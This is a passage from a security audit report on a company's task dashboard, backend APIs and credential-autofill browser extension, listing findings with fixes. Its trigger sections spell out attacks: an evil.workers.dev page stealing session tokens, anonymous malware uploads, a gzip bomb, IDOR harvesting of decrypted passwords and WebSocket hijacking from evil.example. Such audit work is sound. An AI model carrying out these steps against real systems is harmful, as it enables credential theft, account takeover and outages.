| SEC-041 | Logout is not durable: revocation lives in process memory or an evictable Redis key, and the stateless token path revives it | 4 | On logout, also persist revocation in the DB (a per-token jti denylist, or a per-user session_version claim checked in _decode_session_token). |
| SEC-053 | Report preview renders generated HTML in an unsandboxed srcDoc iframe and with document.write into a same-origin tab | 4 | Add sandbox="allow-modals" to the preview iframe (or allow-same-origin without allow-scripts, so print still works). |
| BUG-028 | create_task can return 400 after the task is already committed, and there is no idempotency key, so a retry creates a duplicate | 4 | Accept an optional Idempotency-Key, stored unique on Task, and return the existing task on replay. |

Cross-cutting themes behind the individual findings:
- **No URL-scheme validation anywhere** — task links, capture URLs and output URLs accept `javascript:` server-side and are rendered as `href` / `location.replace` client-side (SEC-015, 4 reviewer findings merged).
- **Trust decided by the client** — launch gating, single-seat locks and dashboard-origin checks live only in the extension (SEC-001, SEC-003); activity time and balances are self-reported (SEC-033, SEC-025, SEC-022).
- **Authorization copied, not centralised** — 7 copies of the session dependency and 34 inline role checks (ARCH-008); roles derived from free-text job titles (SEC-034).
- **Check-then-act without constraints or locks** — usage dedupe, approvals, read receipts, draft numbers, OTP tickets, generation claims (BUG-001, BUG-004, BUG-011, BUG-020, BUG-010, BUG-022).
- **Single process does everything** — API, ~10 sweeps, and in-memory state in one process, run twice by 2 workers (ARCH-001, ARCH-002, ARCH-006).

---

## 6. Findings

Grouped by severity, critical first, in fix-plan order. *Needs verification* = confidence `possible`.

### Critical (1)

#### SEC-001 · Any *.workers.dev / *.onrender.com page is trusted as the dashboard: it can retarget the extension API base and steal the real session token (and receive all captures)
**Severity:** critical · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-346  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-dashboard.js:22` — Extension Background & Credentials (frontend) · **Exposure:** public · **Effort:** S
**Also at:** `browser-extension/tool-hub-autologin-updater-test/manifest.json:113-114 (content_scripts matches for content-dashboard.…`, `browser-extension/tool-hub-autologin-updater-test/manifest.json:96-97 (host_permissions)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:21-26 (DASHBOARD_HOST_SUFFIXES)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:547-557 (isAllowedDashboardUrl)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3158 (senderIsDashboard)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:472-479 (syncAuthContext cookie fallback)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:435-446 (cookie candidates include DEFAULT_API_BAS…`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:1803-1810 (getSettings)`, `browser-extension/tool-hub-autologin-updater-test/background-updater.js:122-131 (1-min force-command poll sends X-Sessi…`, `browser-extension/tool-hub-autologin-updater-test/background-chatgpt-capture.js:314-318 (capture uploads to settings.ap…`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:1660-1686 (launchUrl opened in incognito unvalidat…`, `browser-extension/tool-hub-autologin-updater-test/background-updater.js:66-74 (minVersion from apiBase gates autofill)` (+1 more in findings.json)

**Evidence**
```js
const DASHBOARD_HOST_SUFFIXES = ['.ritzmediaworld.in','.ritzmediaworld.com','.onrender.com','.workers.dev'];
// content-dashboard.js:291  const apiBase = resolveApiBaseFromDashboard();  // = page origin
// background-main.js:476  if (!sessionToken) sessionToken = await readSessionTokenFromCookies(apiBase, dashboardUrl);  // candidates include DEFAULT_API_BASE
// background-main.js:508  nextValues.apiBase = apiBase;
```
**Trigger:** Attacker deploys a free page at https://evil.workers.dev (or evil.onrender.com) and sends the link to a staff member who has the extension. content-dashboard.js is injected (manifest match), isAllowedDashboardPage() passes, and while the tab is focused syncSessionToken({allowApiBaseSwitch:true}) runs every 3s with apiBase=https://evil.workers.dev and an empty localStorage token. syncAuthContext falls back to chrome.cookies.get for https://dashboard.ritzmediaworld.in (DEFAULT_API_BASE candidate) and reads the victim HttpOnly session_id cookie (set at login, backend/routers/auth_router.py:944; dashboard axios uses withCredentials), then stores apiBase=evil. Within 60s rmwPollForceCommand GETs https://evil.workers.dev/api/extension-release/installs/command with header X-Session-Id set to the victim token.

**Impact:** Invariant 'the session token and captured data only ever go to the company backend' is broken from a public, attacker-registrable domain. Attacker gets a 30-day dashboard session (and via /api/it-tools/extension/credential, decrypted passwords + 2FA backup codes for every tool assigned to the victim - see SEC-X03); all later ChatGPT/Claude/etc. capture uploads (full prompt/response text) go to the attacker; attacker answers credential/launch calls with its own data (can make the victim auto-login into an attacker-controlled tool account), can return minVersion=999 to disable auto-login (DoS), can overwrite pendingExtensionLaunches, and can open arbitrary URLs in a focused incognito window via TOOL_HUB_OPEN_INCOGNITO_WINDOW. Same flaw for any dangling/taken-over *.ritzmediaworld.in/.com subdomain. Update integrity itself is safe (ECDSA-signed zip, updater-core.js:137).

**Fix:** Pin exact origins. In manifest content_scripts and host_permissions remove *.onrender.com, *.workers.dev and the *.ritzmediaworld.* wildcards; keep only https://dashboard.ritzmediaworld.in (+ .com). Replace both allowlists with an exact-origin Set:
const DASHBOARD_ORIGINS = new Set(['https://dashboard.ritzmediaworld.in','https://dashboard.ritzmediaworld.com']);
function isAllowedDashboardUrl(u){ try { return DASHBOARD_ORIGINS.has(new URL(u).origin); } catch { return false; } }
In syncAuthContext accept apiBase only if DASHBOARD_ORIGINS.has(apiBase) and read cookies ONLY for that same apiBase (drop DEFAULT_API_BASE/dashboardUrl from buildAuthCookieCandidateUrls). Validate launchUrl in openToolIncognitoWindow against TOOL_SESSION_DOMAINS for the slug and https:. Ship dev/LAN builds as a separate extension with their own manifest. Apply to the old tool-hub-autologin copy too or retire it.

Correction from verification: Fix is correct. Add: (1) never read cookies for a host other than the validated apiBase; delete DEFAULT_API_BASE and dashboardUrl from buildAuthCookieCandidateUrls. (2) background-main.js:3158 must use the same exact-origin Set as the content script, or a stale manifest match will still be trusted. (3) Retire or patch the old tool-hub-autologin copy in the same release; otherwise users still on v0.1.91 stay exposed. Non-breaking for the SPA. It breaks the workers.dev preview dashboard unless that origin is added explicitly.

**Verify:** Unit test isAllowedDashboardUrl('https://x.workers.dev/') === false and syncAuthContext({apiBase:'https://x.workers.dev'}) leaves storage.apiBase unchanged. Manual: serve a test page as https://test.workers.dev via hosts file + self-signed cert, confirm chrome.storage.local apiBase stays https://dashboard.ritzmediaworld.in and no request with X-Session-Id goes to that host (service-worker DevTools Network panel).

**Adversarial check:** confirmed — Traced end to end. manifest content_scripts match https://*.workers.dev/* and *.onrender.com/*; isAllowedDashboardPage() and background isAllowedDashboardUrl() (background-main.js:547-557) accept them, so senderIsDashboard passes at :3335. content-dashboard.js:244 apiBase = page origin; readStoredToken() is empty on the attacker origin, so syncAuthContext (background-main.js:472-479) calls readSe…

---

### High (17)

#### SEC-002 · Unauthenticated employee directory: /api/auth/department/{name}/users
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-306  
**Where:** `backend/routers/auth_router.py:1177` — Auth & Sessions (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/auth_router.py:1234`

**Evidence**
```python
@router.get("/department/{department_name}/users")
def get_users_by_department(department_name: str, role: Optional[str] = None,
    db: Session = Depends(get_operational_db)):
    ... "email": user.email, "employeeId": user.employee_id, "roles": ..., "avatar": user.avatar, "lastLogin": ...
```
**Trigger:** With no session, GET /api/auth/departments (public, lists every department), then GET /api/auth/department/NAME/users for each one returns every active user's name, email, employee ID, roles (shows who is admin), position, full base64 avatar and last-login time. The router has no auth dependency and main.py has no global auth middleware.

**Impact:** Breaks the invariant 'user data is only visible to authenticated employees'. Anyone on the internet can list every staff email and the admin accounts. That is the target list for password spraying against /login (see SEC-A05), and admin sessions unlock the decrypted tool-credential vault. Unbounded base64 avatars also make each call a heavy unauthenticated response.

**Fix:** Add current_user: User = Depends(get_current_user) to both routes. Drop avatar (serve it via a URL) and lastLogin from the payload.

**Verify:** curl -i https://API/api/auth/department/IT/users with no cookie -> expect 401.

**Adversarial check:** confirmed — auth_router.py:1177-1225 has no auth dependency. The router (prefix /api/auth, :74) has no dependencies, there is no auth middleware in main.py, and /departments (:1234) is also public. The response includes email, employeeId, roles, avatar and lastLogin. The only SPA callers (AssignTaskModal.jsx, OverviewTab.jsx via api.js:568) are authenticated screens, so adding auth does not break the SPA.

---

#### SEC-006 · Unauthenticated POST /upload lets anyone store unlimited arbitrary files in the company R2 bucket
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-434  
**Where:** `backend/routers/upload.py:547` — File Upload & Storage (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/upload.py:366`, `backend/routers/upload.py:613`

**Evidence**
```python
@router.post("/upload")
def upload_files(
    files: List[UploadFile] = File(...),
    relative_paths: List[str] = Form(default=[]),
):  # no Depends(get_current_user), no size/type check
    client.upload_fileobj(file.file, _env("R2_BUCKET"), key, ExtraArgs={"ContentType": attachment["mimetype"]})
```
**Trigger:** curl -F files=@malware.exe -F files=@phish.html https://<api>/upload returns 200 with data[].path. Then share https://<api>/api/files/open?path=<path>, which redirects to the file with the attacker-chosen Content-Type.

**Impact:** Invariant: only employees write to company storage. Broken: free file hosting under the company API domain (malware, phishing), unbounded R2 storage cost, and disk exhaustion because Starlette spools each UploadFile to local temp disk. Chains with SEC-B04 (thumbnail on a huge uploaded file causes OOM). The authenticated presign endpoints next to it show auth was intended.

**Fix:** Add _current_user: User = Depends(get_current_user) to upload_files, or delete the legacy route if the SPA only uses /api/uploads/presign. Enforce a max size (reject file.size > UPLOAD_MAX_BYTES) and a content-type allowlist; store text/html and svg as application/octet-stream.

**Verify:** pytest: anonymous multipart POST /upload returns 401; authenticated oversize file returns 413.

**Adversarial check:** confirmed — upload.py:547-588 has no auth, size or type check, and file.content_type is stored as the R2 ContentType. Both callers already send credentials: the SPA uploadFilesLegacy (api.js:243, axios withCredentials plus X-Session-Id) and the extension (background-main.js:2390, X-Session-Id plus credentials include). Adding get_current_user is therefore non-breaking.

---

#### SEC-010 · Unauthenticated gzip bomb on Claude Code OTLP endpoint: the body is decompressed without a limit before the token is checked
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-409  
**Where:** `backend/providers/claude_code/router.py:140` — Provider Capture APIs (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/providers/claude_code/router.py:208`, `backend/providers/claude_code/router.py:137`, `backend/providers/claude_code/router.py:142`, `backend/providers/claude_code/router.py:137-146`, `backend/providers/claude_code/router.py:208-209`, `backend/providers/claude_code/constants.py:29`

**Evidence**
```python
raw = await request.body()
if len(raw) > MAX_OTLP_BODY_BYTES: ...          # 10 MB, compressed size only
if "gzip" in (request.headers.get("content-encoding") or "").lower():
    raw = gzip.decompress(raw)                     # whole output in RAM, on the event loop
    if len(raw) > MAX_OTLP_BODY_BYTES: ...        # checked only after full decompression
```
**Trigger:** Anonymous POST /api/providers/claude-code/otlp/v1/logs with Content-Encoding: gzip and a body of 10 MB gzip of zeros (about 10 GB decompressed). No Authorization header needed: _resolve_claude_token runs after _read_json_body.

**Impact:** One request makes the uvicorn worker allocate gigabytes and blocks its event loop (decompress runs in the async handler), so the whole dashboard API goes down or is OOM-killed. Invariant broken: unauthenticated input is bounded before processing.

**Fix:** Resolve the Bearer token before reading the body, then decompress with a cap: d = zlib.decompressobj(16 + zlib.MAX_WBITS); out = d.decompress(raw, MAX_OTLP_BODY_BYTES + 1); if len(out) > MAX_OTLP_BODY_BYTES or d.unconsumed_tail: raise HTTPException(413). Run it in the threadpool and read the body with a streaming size cap.

Correction from verification: Also read the body via request.stream() with a running byte cap. Otherwise a 2 GB uncompressed body is buffered before the 10 MB check. Resolve the Bearer token first: it only needs the header and a DB lookup in the threadpool.

**Verify:** Unit test: POST 1 MB gzip expanding to 100 MB returns 413 with tracemalloc peak under 20 MB; POST without Bearer returns 401 before decompression.

**Adversarial check:** confirmed — providers/claude_code/router.py:133-146: await request.body() buffers the whole body (any size) before the length check, and gzip.decompress runs unbounded on the event loop before the token check (_resolve_claude_token runs later in the threadpool, :208-211). One anonymous request of about 10 MB gzip of zeros (about 10 GB decompressed) OOMs the worker. Severity is high (DoS), not critical.

**Merged duplicates:** REL-001 (bugs-B): Unauthenticated gzip decompression bomb in the Claude Code OTLP endpoint (decompressed in full on the…

---

#### SEC-009 · IDOR: any employee can fetch the decrypted password of any credential via credential_id
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-639  
**Where:** `backend/routers/it_tools_router.py:1201` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:3112`, `backend/routers/it_tools_router.py:3133`, `backend/routers/it_tools_router.py:3170`, `backend/routers/it_tools_router.py:3788`, `backend/routers/it_tools_router.py:3476`

**Evidence**
```python
explicit_credential = (db.query(ITPortalToolCredential)
    .filter(ITPortalToolCredential.id == explicit_id,
            ITPortalToolCredential.tool_id == tool_id).first())
if explicit_credential:
    return explicit_credential
# caller /extension/credential then returns decrypt_secret(password_encrypted) + backupCodes
```
**Trigger:** Any signed-in employee (workplace access is on by default: enforce_active_task_policy false) sends POST /api/it-tools/extension/credential {"tool_slug":"chatgpt","credential_id":N} with their own X-Session-Id and iterates N. The extension_ticket is optional, and the explicit id is never checked against the caller's assignment, the scope (company/user) or is_active.

**Impact:** Breaks the vault invariant 'a user only receives credentials assigned to them'. An employee can harvest the plaintext login, password and 2FA backup codes of every company account and every other user's personal credential for every extension-autofill tool, including revoked (is_active=false) assignments. Audit logs record it, but nothing blocks it. The same unscoped lookup lets any user attach usage events and balance snapshots to accounts they don't use.

**Fix:** Only honour an explicit id when it is the credential the caller resolves to:
```python
resolved = _resolve_tool_credential(db, tool_id, user_id)
if explicit_id > 0 and resolved and explicit_id not in {resolved.id, resolved.linked_credential_id}:
    return None  # or raise 403
return resolved
```
For /extension/credential use _resolve_tool_credential directly (as /extension/totp and /tools/{id}/launch already do) and ignore payload.credential_id. Add a test that user B gets 403 with user A's credential id.

Correction from verification: The fix must keep the extension working: it sends credential_id for continuation launches. Accept explicit_id only if it equals resolved.id or resolved.linked_credential_id, and keep is_active filtering. Apply the same guard everywhere _resolve_usage_event_credential is used (usage-event, balances: SEC-025).

**Verify:** pytest: create a company credential C assigned to user A only; as user B POST /extension/credential {tool_slug, credential_id: C.id} -> expect 403 (today: 200 with password). Repeat with an inactive credential.

**Adversarial check:** confirmed — _resolve_usage_event_credential (it_tools_router.py:1192-1212) returns any credential whose id matches and whose tool_id equals the requested tool, with no user, scope or is_active check. /extension/credential (:3133) passes payload.credential_id and returns decrypt_secret(password) plus all backup codes. Only get_current_user_with_workplace_tools_access guards it. Any employee can harvest every…

---

#### SEC-012 · Legacy /api/approvals router lets any logged-in user approve/reject any task and list every submitted task
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-862  
**Where:** `backend/routers/approvals.py:75` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/approvals.py:44`, `backend/routers/approvals.py:111`, `backend/main.py:904`, `backend/routers/approvals.py:58`, `backend/routers/approvals.py:94-127 reject_task`, `backend/routers/approvals.py:32-55 get_pending returns every submitted task to anyone, unpaginated`, `backend/main.py:904 router mounted`

**Evidence**
```python
task = db.query(Task).filter(Task.id == task_id).first()
...
task.status = "approved"   # no creator/approver/role check
# reject: task.status = "rejected"
# pending: db.query(Task).filter(Task.status == "submitted").all() -> task.to_dict()
```
**Trigger:** Any authenticated employee: POST /api/approvals/123/approve (or /reject) with their session cookie; GET /api/approvals/pending returns every submitted task company-wide. The endpoint takes no body, so with SameSite=None cookies a cross-site form POST also works (CSRF).

**Impact:** Breaks the invariant: only can_approve()/can_approve_stage() users may approve a task. Bypasses the approval workflow (no history, notifications, state machine), lets anyone reject the work of others, and leaks title/description/project of all submitted tasks. The frontend does not call this router: dead legacy code that is still mounted.

**Fix:** Delete routers/approvals.py and app.include_router(approvals.router) in main.py (the real flow is /api/tasks/{id}/actions/approve). If kept, route through tasks_router.approve_task/can_approve and filter pending to tasks the caller can approve.

**Verify:** Test: as a non-participant employee POST /api/approvals/{id}/approve and expect 404 after removal (403 if kept); grep frontend for /api/approvals: no hits.

**Adversarial check:** confirmed — routers/approvals.py is mounted at main.py:904. approve and reject only require any session, and /pending returns every submitted task (TaskStatus.SUBMITTED=submitted, models_new.py:24). No SPA or extension caller references /api/approvals, so deleting the router is non-breaking. The body-less POST is CSRF-able cross-site with the SameSite=None cookie: top-level form POSTs are first-party navigat…

**Merged duplicates:** BUG-002 (bugs-A): /api/approvals/{id}/approve and /reject let any logged-in user approve or reject any task

---

#### SEC-014 · Tool launch response ships the shared account decrypted login, 2FA backup codes and API key to every assigned user browser, even for extension-autofill tools
**Severity:** high · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-200  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:3246` — Workspace Tools Launcher (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:5116-5124`, `backend/routers/it_tools_router.py:5194`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:4250-4265`, `backend/routers/it_tools_router.py:5116`, `backend/routers/it_tools_router.py:3185`

**Evidence**
```jsx
const response = await itToolsAPI.launchTool(tool.id);
setLaunchResult(response);
# backend:
"loginIdentifier": decrypt_secret(credential.login_identifier_encrypted),
"password": None if ... effective_extension_autofill else decrypt_secret(...),
"backupCodes": _decode_backup_codes(credential),
"apiKey": decrypt_secret(credential.api_key_encrypted),
```
**Trigger:** Any user assigned to a shared tool clicks Launch and opens DevTools -> Network -> POST /api/it-tools/tools/{id}/launch. The response contains credential.backupCodes and credential.apiKey for the company account, even though the extension, not the user, is supposed to log in. The password is also returned for manual_credential tools.

**Impact:** Breaks the rule that shared credentials reach only the extension autofill path. With the login email plus the 2FA backup codes, an employee or departing contractor can take over or lock out the paid company account. The API key gives billable access with no dashboard audit trail.

**Fix:** In launch_tool, return only what the SPA renders. For effective_extension_autofill tools send credential {scope, loginMethod} and nothing decrypted. Never send backupCodes or apiKey to the SPA; serve them only through /extension/credential, bound to the extension ticket. In Tools.jsx, strip secret fields before setLaunchResult, and keep the copy-password path only for tools whose policy is manual_credential.

Correction from verification: Tools.jsx copy-password and manual login flows read launchResult.credential. Keep loginIdentifier and password only when launch policy is manual_credential, and remove backupCodes and apiKey unconditionally. Check Tools.jsx:4250-4265 and :4508/:4526 before shipping.

**Verify:** Integration test: POST /tools/{id}/launch for an extension_autofill tool returns JSON with no backupCodes, apiKey or loginIdentifier keys, and extension autofill still works end-to-end through /extension/credential.

**Adversarial check:** confirmed — launch_tool (it_tools_router.py:5116-5124) returns loginIdentifier, backupCodes and apiKey decrypted for every tool, and the password for non-autofill tools, to the SPA. Same root cause as SEC-003: the rule that users never see shared credentials is enforced only in the UI.

**Merged duplicates:** LEAK-004 (security-A): Launch response sends decrypted 2FA backup codes and API keys to the web SPA

---

#### SEC-007 · Unauthenticated thumbnail and folder-zip endpoints read whole objects into memory and run ffmpeg/Pillow on attacker-uploaded content
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-400  
**Where:** `backend/routers/upload.py:656` — File Upload & Storage (backend) · **Exposure:** public · **Effort:** M
**Also at:** `backend/routers/upload.py:284`, `backend/routers/upload.py:311`, `backend/routers/upload.py:738`, `backend/routers/upload.py:748`

**Evidence**
```python
obj = client.get_object(Bucket=bucket, Key=r2_key)
body = obj["Body"].read()          # entire object, any size
thumbnail_bytes = _generate_video_thumbnail_bytes(body, width)  # ffmpeg, up to 2 x 25 s
...
zip_file.writestr(entry_name, obj["Body"].read())  # download-folder: every path= into one BytesIO
```
**Trigger:** Upload a 2 GB file named x.mp4 through anonymous /upload (SEC-B02). Then send GET /api/files/thumbnail?path=<key>&width=121 up to width=960 in parallel (each width is a new cache key), or GET /api/files/download-folder with path=<key> repeated 50 times.

**Impact:** An anonymous caller can exhaust memory (object size times N copies) and CPU (ffmpeg up to 50 s per call) on the single API instance. Invariant broken: per-request work is bounded. ffmpeg also probes attacker-controlled container formats (for example an HLS or concat playlist renamed .mp4), which has allowed SSRF or local-file reads in some ffmpeg builds. Needs checking against the deployed version.

**Fix:** Require auth (SEC-B01). Call head_object first and reject ContentLength above THUMBNAIL_MAX_SOURCE_BYTES (e.g. 200 MB). Cap download-folder total bytes and items, and stream the zip via SpooledTemporaryFile. Run ffmpeg with -protocol_whitelist file and a forced demuxer, behind a semaphore of 1-2 concurrent runs. Allow only a few fixed widths.

Correction from verification: Also pass -f with the expected container and -protocol_whitelist file to ffmpeg, and stream download-folder through a SpooledTemporaryFile with a total-bytes and item-count cap.

**Verify:** Load test: 20 concurrent thumbnail requests on a 1 GB object get a quick 413 and RSS stays stable; unit test that an #EXTM3U file named .mp4 is rejected.

**Adversarial check:** confirmed — thumbnail_file (upload.py:619-677) calls obj[Body].read() on the whole object with no head_object size check, then writes it to a tempdir for ffmpeg (two 25 s runs). download_folder (:709-760) builds an in-memory zip of any number of path= items. Both are anonymous, and anonymous /upload supplies the large object. The ffmpeg input file has no extension, so ffmpeg probes the format. The HLS/concat…

---

#### SEC-029 · Unauthenticated media-push endpoints let anyone replace a generation stored asset and set its canonical URL _(verifier changed severity from medium)_
**Severity:** high · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-306  
**Where:** `backend/providers/suno/router.py:278` — Provider Capture APIs (backend) · **Exposure:** public · **Effort:** M
**Also at:** `backend/providers/suno/router.py:310`, `backend/providers/elevenlabs/router.py:227`, `backend/providers/elevenlabs/router.py:252`, `backend/providers/envato/router.py:181`, `backend/providers/epidemicsound/router.py:191`, `backend/providers/epidemicsound/router.py:273`, `backend/providers/splice/router.py:181`

**Evidence**
```python
@router.post("/capture/audio", response_model=CaptureAudioResult)
def capture_audio(payload: CaptureAudioIn, db: Session = Depends(get_operational_db)):  # no actor/ticket check
    ...
    if payload.audio_url and not generation.media_url:
        generation.media_url = payload.audio_url
        _sync_canonical_asset_url(db, generation)
```
**Trigger:** Anonymous POST /api/providers/suno/capture/audio with clip_id set to a Suno clip UUID (from a public suno.com/song/<id> link or the dashboard), audio_url=https://evil.example/x, audio_base64 of ID3-prefixed bytes and is_download=true. ElevenLabs works the same way (history_item_id is shown on dashboard cards).

**Impact:** Invariant broken: only the capturing employee extension writes a generation media. An outsider, or any employee with no audit trail, can point the dashboard and credit views at an attacker URL (GenerationRecord.canonical_asset_url), plant arbitrary bytes as the mirrored asset (first write wins), and set downloaded_at (Downloads reports). envato, epidemicsound and splice key on random UUID client_event_ids, so in practice only someone who has seen those ids can exploit them.

**Fix:** Require the same ticket/session actor as /capture/events (resolve_<provider>_actor with payload.usage_ticket/extension_ticket) and check actor.id == generation.owner_user_id (or the capture event user_id). Validate audio_url against the provider CDN host allowlist. Systemic: one shared require_capture_actor dependency on every /capture/* route.

Correction from verification: Besides the actor check, accept audio_url only if it is https and on the provider CDN allowlist. The SEC-015 fix (allow only http(s) in resolve_output_url and in the frontend before navigating) closes this for every provider.

**Verify:** pytest: POST /capture/audio without a ticket returns 401/403; with another user ticket returns 403; with the owner ticket returns 200.

**Adversarial check:** upgraded — Unauthenticated POST suno /capture/audio (router.py:278-311) sets media_url to any string, with no scheme check (schemas.py:94), when the field is empty. resolve_output_url returns that raw value for unmirrored rows (facts.py:1213-1216), and OpenOutputPage.jsx:57 calls window.location.replace(data.url). So an anonymous attacker can plant a javascript: URL that runs in the dashboard origin (the SE…

---

#### CHK-001 · Auth dependencies in tasks/approvals/drafts/archive/activity swallow every exception into 401, and the SPA logs users out on any 401: DB/Redis overload becomes a mass-logout + login stampede
**Severity:** high · **Confidence:** likely · **Category:** reliability · **CWE:** CWE-755  
**Where:** `backend/routers/tasks_router.py:1750` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:1750`, `backend/routers/approvals.py:16`, `backend/routers/drafts_router.py:138`, `backend/routers/archive_router.py:17`, `backend/routers/activity_router.py:139`, `my-dashboard/src/services/api.js:411`

**Evidence**
```python
try:
    return resolve_session_user(resolved_session_id, db, raise_on_missing=False)
except Exception:   # approvals/drafts/archive use bare except:
    return None
# api.js: if (status === 401) { clearStoredSessionToken(); window.location.href = '/login'; }
```
**Trigger:** Connection limiter/QueuePool times out (ConnectionPoolSaturatedError / sqlalchemy TimeoutError, which main.py maps to 503 elsewhere) or the auth Redis client is in its 30 s disabled cooldown (RuntimeError) during a burst, e.g. after a deploy when every tab reconnects and refetches.

**Impact:** Saturates: DB connections (25/worker), then login. Breaks at: the first pool-timeout burst (~50+ concurrent DB-bound requests per worker). Because: the 73 endpoints using these dependencies turn a transient 503 into 'Not authenticated'; the SPA deletes the stored token and sends every open tab to /login, then all users log in again (bcrypt + DB + Redis rate limit), so the overload keeps itself going. These copies also skip the session_fingerprint device check that auth_router/permissions.get_current_user enforce.

**Fix:** Delete the 5 copies and import one get_optional_user from utils/permissions.py that only maps HTTPException(401) to None, re-raises everything else (pool/Redis errors reach the existing 503 handlers) and passes session_fingerprint. In api.js, only clear the token for the auth reasons ('Session expired', 'Invalid session', 'Session revoked', 'Not authenticated'), never on 503.

Correction from verification: Also note that clearStoredSessionToken does not clear the HttpOnly cookie, so /login may bounce straight back via /api/auth/me while the DB is still down. Make the interceptor ignore 401s whose detail is not one of the auth reasons, and return 503 from the shared dependency.

**Verify:** Test: monkeypatch resolve_session_user to raise ConnectionPoolSaturatedError; GET /api/tasks/inbox must return 503, not 401. k6 60 VUs on /api/tasks/inbox with DB_POOL_SIZE=2; assert zero 401s.

**Adversarial check:** confirmed — tasks_router.py:1750-1761 catches every Exception into None, and the routes map None to 401 (e.g. create_task :3997). The api.js:407-428 interceptor clears the token and redirects every non-public route on any 401. Pool timeouts and the Redis-required RuntimeError (auth.py:147-172 in production) therefore become mass logouts. The amplification loop is plausible but not demonstrated, so likely.

---

#### SEC-044 · Edge worker reflects any *.workers.dev / *.onrender.com / localhost / 192.168.* origin with credentials, compares the purge secret non-constant-time, and marks per-user responses Cache-Control: public _(needs verification; verifier changed severity from low)_
**Severity:** high · **Confidence:** possible · **Category:** security · **CWE:** CWE-942  
**Where:** `my-dashboard/cloudflare/worker.js:30` — Edge Worker (infra) · **Exposure:** public · **Effort:** S
**Also at:** `my-dashboard/cloudflare/worker.js:51`, `my-dashboard/cloudflare/worker.js:161`, `my-dashboard/cloudflare/worker.js:266`, `render.yaml:42`

**Evidence**
```js
/^https:\/\/.*\.onrender\.com$/i.test(origin)
|| /^https:\/\/.*\.workers\.dev$/i.test(origin)
|| host === "localhost" ... || host.startsWith("192.168.")
nextHeaders.set("Cache-Control", "public, max-age=..., s-maxage=...")
if (!secret || secret !== env.PURGE_SECRET) {
```
**Trigger:** If users sign in through rmwworker.sarabjeet.workers.dev (CLOUDFLARE_HYPERDRIVE.md suggests it as VITE_API_URL), an attacker page on a free evil.workers.dev can fetch /api/* with credentials and read responses. Today VITE_API_URL is the dashboard domain, so exposure is limited. The cache key includes a session hash (no cross-user cache poisoning found). The extension trusts the same suffixes (content-dashboard.js:19) - needs the extension reviewer.

**Impact:** Breaks the invariant: only first-party origins read credentialed responses; per-user JSON also marked cacheable by shared proxies.

**Fix:** Allow only exact configured origins (FRONTEND_URL/CORS_ORIGINS); use Cache-Control private for per-session routes; constant-time purge secret compare (crypto.subtle.timingSafeEqual).

Correction from verification: Replace isAllowedOrigin with an exact-match list from env.CORS_ORIGINS only.

**Verify:** Request with Origin: https://x.workers.dev and expect no ACAO; cached responses carry Cache-Control: private.

**Adversarial check:** upgraded — Outside the requested set. my-dashboard/cloudflare/worker.js:30-37 reflects any https workers.dev, onrender.com, localhost or 192.168 origin with Access-Control-Allow-Credentials true on every proxied /api response, and handleCorsPreflight (:73-79) approves X-Session-Id and JSON preflights. The worker is deployed (render.yaml EDGE_CACHE_PURGE_URL points at rmwworker.sarabjeet.workers.dev). If any…

---

#### SEC-013 · Cross-site WebSocket hijacking / CSRF: cookie-authenticated notification socket and body-less POSTs have no Origin or CSRF check while the session cookie is SameSite=None
**Severity:** high · **Confidence:** likely · **Category:** security · **CWE:** CWE-1385  
**Where:** `backend/routers/tasks_router.py:357` — Tasks API (backend) · **Exposure:** public · **Effort:** M
**Also at:** `backend/routers/tasks_router.py:5893`, `backend/routers/auth_router.py:517`, `render.yaml:15`, `backend/routers/direct_messages_router.py:1092`, `backend/routers/approvals.py:58`

**Evidence**
```python
return (
    websocket.cookies.get("session_id")
    or websocket.query_params.get("session_token") ...
# notifications_ws: verify_session_token(...) then notification_hub.connect(user_id, websocket)  -- no Origin check
# auth_router: cookie_samesite = configured_samesite or ("none" if (cookie_secure and is_cross_site) else "lax")
```
**Trigger:** A logged-in employee visits https://evil.example whose JS runs new WebSocket("wss://dashboard.ritzmediaworld.in/api/tasks/ws/notifications"). The browser attaches the SameSite=None session_id cookie (CORS does not apply to WebSockets) and the attacker receives every pushed event live. The same page can submit cross-site form POSTs to body-less state-changing routes (approvals, mark-seen, notification delete).

**Impact:** Breaks the invariant: only the user session itself reads its live events. Pushed payloads carry full direct-message text (metadata.messageText), comment previews, task titles and sender names. No CSRF token, Origin or Sec-Fetch-Site check exists anywhere in the backend.

**Fix:** In notifications_ws reject the upgrade unless the Origin header passes main._origin_allowed(); require the rmw-token subprotocol and drop cookie/query fallbacks (the SPA already uses the subprotocol). Systemic: middleware rejecting unsafe methods whose Origin/Sec-Fetch-Site is cross-site and not allowlisted; SameSite=Lax where frontend and API share a site.

